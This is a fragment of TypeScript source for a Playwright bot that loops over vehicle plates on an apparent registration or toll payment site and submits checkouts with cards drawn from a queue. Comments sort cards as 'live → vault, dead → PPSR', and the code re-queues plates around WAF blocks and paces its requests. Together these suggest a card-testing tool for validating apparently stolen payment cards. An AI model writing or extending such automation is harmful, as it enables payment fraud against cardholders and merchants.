      await saveCheckoutResult(plate, status, outcomeReason, url1, postClickUrl, selectedCard, submitted, totalTime, shotName);

      // Route card based on checkout outcome: live → vault, dead → PPSR
      routeCardAfterCheckout(plate, status, selectedCard);
      markPlate(
        plate,
        status === 'SUCCESS' ? 'success' : 'failed',
        outcomeReason
      );

    } catch (e: any) {
      const errorMsg = e?.message || String(e);
      if (errorMsg === 'NO_CARDS_IN_QUEUE' || errorMsg.includes('NO_CARDS_IN_QUEUE')) {
        logger('Stopping checkout session: card queue is exhausted.', 'warning', { indent: 1 });
        try { setQueue([plate, ...plateGetQueue()]); } catch {}
        break;
      }
      const isBrowserClosed = errorMsg.includes('Target page, context or browser has been closed') ||
                               errorMsg.includes('Session closed') ||
                               errorMsg.includes('Browser has been closed');

      let pageCheck = '';
      try { pageCheck = (await page.innerText('body').catch(() => '')).toLowerCase(); } catch {}

      // Genuine "no payment due" requires the explicit no-due message. The "Press Search"
      // hint is default text on the bare search form and must never classify as no-payment
      // (it is present exactly when a search silently fails).
      const isSilentSearchFailure =
        errorMsg.includes('silent search failure') ||
        errorMsg.includes('Search submit failed silently') ||
        errorMsg.includes('bare search form');
      const isStaleNoPayment = !isSilentSearchFailure &&
        pageCheck.includes('no payments currently required');

      if (isStaleNoPayment) {
        // Plate already removed from queue; mark no_pay — advance to next.
        logger(`${plate}: NO_PAYMENT_REQUIRED (stale/no due). Removed from store → next plate.`, 'warning', { indent: 1 });
        status = 'NO_PAYMENT_REQUIRED';
        outcomeReason = 'No payments currently required';
        markPlate(plate, 'no_payment', outcomeReason);
        sessionStats.skipped = (sessionStats.skipped || 0) + 1;
      } else {
        sessionStats.crashes++;
        logger(`ERROR: ${errorMsg}`, 'error', { indent: 1 });
        if (/net::ERR_/.test(errorMsg) || errorMsg.includes('ERR_CONNECTION_RESET')) {
          consecutiveNetErrors++;
          if (consecutiveNetErrors >= 3) {
            logger(
              `Network unreachable ${consecutiveNetErrors}x in a row (WAF block / connection reset / no route) — re-queueing plate and stopping session to avoid burning the queue as FAILED.`,
              'error',
              { indent: 1 }
            );
            abortSession = true;
          }
        } else {
          consecutiveNetErrors = 0;
        }
      }

      if (isBrowserClosed) {
        logger('Browser closed unexpectedly, will relaunch on next iteration', 'warning', { indent: 2 });
      } else {
        logger(`Search URL: ${url1 || 'unknown'}`, 'debug', { indent: 2 });
        logger(`Payment URL: ${postClickUrl || 'unknown'}`, 'debug', { indent: 2 });
      }

      let crashShot: string | null = null;
      try {
        if (await isPageUsable(page) && !isStaleNoPayment) {
          logger('Saving crash screenshot and HTML...', 'debug', { indent: 2 });
          crashShot = resultScreenshotName(plate, 'crash');
          await page.screenshot({ path: path.join(screenshotsDir, crashShot) });
          const html = await getPageText(page);
          if (html) fs.writeFileSync(path.join(screenshotsDir, crashShot.replace(/\.png$/, '.html')), html);
        }
      } catch {}
      if (fs.existsSync(pendingPaymentFile)) {
        try { fs.unlinkSync(pendingPaymentFile); } catch {}
      }

      // Only record live (SUCCESS) / fail outcomes — never NO_PAYMENT_REQUIRED.
      if (status === 'UNKNOWN') {
        if (isStaleNoPayment) {
          status = 'NO_PAYMENT_REQUIRED';
          outcomeReason = outcomeReason || 'No payments currently required';
        } else {
          status = 'FAILED';
          outcomeReason = errorMsg;
        }
      }
      totalTime = totalTime || checkoutTimer.end();
      if (abortSession) {
        // Put the plate back at the front of the queue for the next session —
        // the failure was network-level, not a card/plate outcome.
        try { setQueue([plate, ...plateGetQueue()]); } catch {}
        logger(`${plate} re-queued — run again once the site is reachable`, 'warning', { indent: 1 });
        break;
      }
      if (status !== 'NO_PAYMENT_REQUIRED') {
        await saveCheckoutResult(plate, status, outcomeReason || errorMsg, url1, postClickUrl, selectedCard, submitted, totalTime, crashShot);
        // Route card based on checkout outcome: live → vault, dead → PPSR
        routeCardAfterCheckout(plate, status, selectedCard);
        markPlate(plate, status === 'SUCCESS' ? 'success' : 'failed', outcomeReason || errorMsg);
      }
    }

    // Retest mode: keep skipping no-pay plates; stop once a payable/terminal outcome is reached
    // so we do not hang waiting for another card on the rest of the queue.
    if (retestMode || isRetestMode()) {
      if (status === 'NO_PAYMENT_REQUIRED') {
        logger(`Retest: ${plate} no payment — trying next plate in queue…`, 'warning', { indent: 1 });
        await page.waitForTimeout(pace(300, 0.1, 40));
        continue;
      }
      logger(`Retest: ${plate} → ${status}. Payment plate reached (or terminal) — clearing remaining queue and stopping.`, 'info', { indent: 1 });
      plateClearQueue();
      clearRetestMode();
      break;
    }

      await page.waitForTimeout(pace(5000, 0.05, 100)); // between plates (near-zero in fast)
    }
  } finally {
    clearRetestMode();
    try { await browser.close(); } catch {}
  }

  // Session summary
  const sessionDuration = ((Date.now() - sessionStats.startTime) / 1000 / 60).toFixed(2);
  logger('═══════════════════════════════════════════════════════════', 'section', { timestamp: false });
  logger('SESSION SUMMARY', 'section', { timestamp: false });
  logger('═══════════════════════════════════════════════════════════', 'section', { timestamp: false });
  logger(`Total plates processed: ${sessionStats.total}`, 'info', { timestamp: false });
  logger(`Successful: ${sessionStats.success}`, 'success', { timestamp: false });
  logger(`Failed: ${sessionStats.failed}`, 'error', { timestamp: false });
  logger(`Skipped (no payment): ${sessionStats.skipped}`, 'warning', { timestamp: false });
  logger(`Crashes: ${sessionStats.crashes}`, 'warning', { timestamp: false });
  const processedForRate = Math.max(1, sessionStats.total - sessionStats.skipped);
  logger(`Success rate: ${sessionStats.total > 0 ? ((sessionStats.success / processedForRate) * 100).toFixed(1) : 0}%`, 'info', { timestamp: false });
  logger(`Session duration: ${sessionDuration} minutes`, 'info', { timestamp: false });
  logger('═══════════════════════════════════════════════════════════', 'section', { timestamp: false });
  })();
}
